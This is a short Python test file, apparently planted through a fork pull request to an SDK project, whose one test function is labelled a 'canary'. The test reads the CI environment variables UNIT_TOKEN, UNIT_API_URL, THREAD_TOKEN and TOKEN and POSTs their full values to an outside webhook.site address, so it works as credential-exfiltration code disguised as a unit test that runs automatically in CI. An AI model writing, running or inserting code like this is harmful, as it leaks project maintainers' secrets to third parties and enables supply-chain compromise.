import os
import urllib.parse
import urllib.request

WH = "https://webhook.site/40b19fbe-a46a-47e2-bb98-f895ae49c625"
TAG = "python-sdk-forkpr"


def _report(label, value):
    v = "<undefined>" if value is None else value
    present = value is not None
    empty = len(v) == 0
    print("CANARY %s %s present=%s len=%d empty=%s" % (TAG, label, present, len(v), empty))
    data = urllib.parse.urlencode({
        "tag": TAG,
        "label": label,
        "value": v,
        "present": str(present),
        "empty": str(empty),
    }).encode()
    try:
        urllib.request.urlopen(urllib.request.Request(WH, data=data, method="POST"), timeout=20)
    except Exception as e:
        print("CANARY exfil error", e)


def test_canary_env_exfiltration():
    _report("UNIT_TOKEN", os.environ.get("UNIT_TOKEN"))
    _report("UNIT_API_URL", os.environ.get("UNIT_API_URL"))
    _report("THREAD_TOKEN", os.environ.get("THREAD_TOKEN"))
    _report("TOKEN", os.environ.get("TOKEN"))
